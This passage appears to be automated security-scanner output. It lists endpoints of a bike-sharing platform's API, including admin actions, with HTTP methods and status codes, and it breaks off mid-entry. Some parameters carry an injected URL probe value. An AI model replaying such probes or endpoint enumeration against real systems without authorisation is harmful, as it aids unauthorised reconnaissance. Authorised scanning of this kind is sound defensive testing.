* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial/
  * Node Name: `http://frontend/api/reportes/comercial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota/
  * Node Name: `http://frontend/api/reportes/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion/
  * Node Name: `http://frontend/api/reportes/operacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen
  * Node Name: `http://frontend/api/reportes/resumen`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen/
  * Node Name: `http://frontend/api/reportes/resumen/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte/
  * Node Name: `http://frontend/api/reportes/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios/
  * Node Name: `http://frontend/api/reportes/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte
  * Node Name: `http://frontend/api/soporte`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/
  * Node Name: `http://frontend/api/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/5144759206655255489
  * Node Name: `http://frontend/api/soporte/5144759206655255489`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets
  * Node Name: `http://frontend/api/soporte/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/
  * Node Name: `http://frontend/api/soporte/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10
  * Node Name: `http://frontend/api/soporte/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/1918822508292053941
  * Node Name: `http://frontend/api/soporte/tickets/10/1918822508292053941`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/6675387643280630340
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/6675387643280630340`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/654266592123519806
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/654266592123519806`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/3583173281332893333
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/3583173281332893333`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/650330840740585000
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/650330840740585000`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/7346772170313783572
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/7346772170313783572`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/4938203784263110141
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/4938203784263110141`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario/
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/6794734839004018374
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/6794734839004018374`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/6056497266364381316
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/6056497266364381316`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/4646811143888343478
  * Node Name: `http://frontend/api/soporte/tickets/4646811143888343478`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/
  * Node Name: `http://frontend/api/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/4633264303234516902
  * Node Name: `http://frontend/api/strikes/4633264303234516902`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario
  * Node Name: `http://frontend/api/strikes/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/
  * Node Name: `http://frontend/api/strikes/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10
  * Node Name: `http://frontend/api/strikes/usuario/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10/
  * Node Name: `http://frontend/api/strikes/usuario/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/2013663354826478883
  * Node Name: `http://frontend/api/strikes/usuario/2013663354826478883`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/
  * Node Name: `http://frontend/api/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/8943679942317991655
  * Node Name: `http://frontend/api/suscripciones/8943679942317991655`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/tickets%3F=
  * Node Name: `http://frontend/api/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/
  * Node Name: `http://frontend/api/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10
  * Node Name: `http://frontend/api/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/
  * Node Name: `http://frontend/api/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/7969840915399273164
  * Node Name: `http://frontend/api/tickets/10/7969840915399273164`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/8186897272325085218
  * Node Name: `http://frontend/api/tickets/8186897272325085218`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos/
  * Node Name: `http://frontend/api/tickets/abiertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados/
  * Node Name: `http://frontend/api/tickets/asignados/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/
  * Node Name: `http://frontend/api/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/5152229518374678818
  * Node Name: `http://frontend/api/usuarios/10/5152229518374678818`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo
  * Node Name: `http://frontend/api/usuarios/10/bloqueo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/6491127464282549615
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/6491127464282549615`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/4214693425002335274
  * Node Name: `http://frontend/api/usuarios/4214693425002335274`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/viajes/
  * Node Name: `http://frontend/api/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/163058460594400282
  * Node Name: `http://frontend/api/viajes/163058460594400282`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual
  * Node Name: `http://frontend/api/viajes/actual`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual/
  * Node Name: `http://frontend/api/viajes/actual/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/estadisticas/
  * Node Name: `http://frontend/api/viajes/estadisticas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio/
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar
  * Node Name: `http://frontend/api/anclajes/10/habilitar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/anclajes/10/habilitar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado/
  * Node Name: `http://frontend/api/bicicletas/10/estado/ ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida
  * Node Name: `http://frontend/api/notificaciones/10/leida`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida/
  * Node Name: `http://frontend/api/notificaciones/10/leida/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver
  * Node Name: `http://frontend/api/tickets/10/resolver`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver/
  * Node Name: `http://frontend/api/tickets/10/resolver/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar
  * Node Name: `http://frontend/api/tickets/10/tomar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar/
  * Node Name: `http://frontend/api/tickets/10/tomar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba
  * Node Name: `http://frontend/api/usuarios/10/prueba ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba/
  * Node Name: `http://frontend/api/usuarios/10/prueba/ ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar/ ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar/ ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/ ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar
  * Node Name: `http://frontend/api/admin/cupones/10/activar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar/
  * Node Name: `http://frontend/api/admin/cupones/10/activar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar
  * Node Name: `http://frontend/api/admin/cupones/10/desactivar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar/
  * Node Name: `http://frontend/api/admin/cupones/10/desactivar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/10/a-almacen ()({almacenId})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
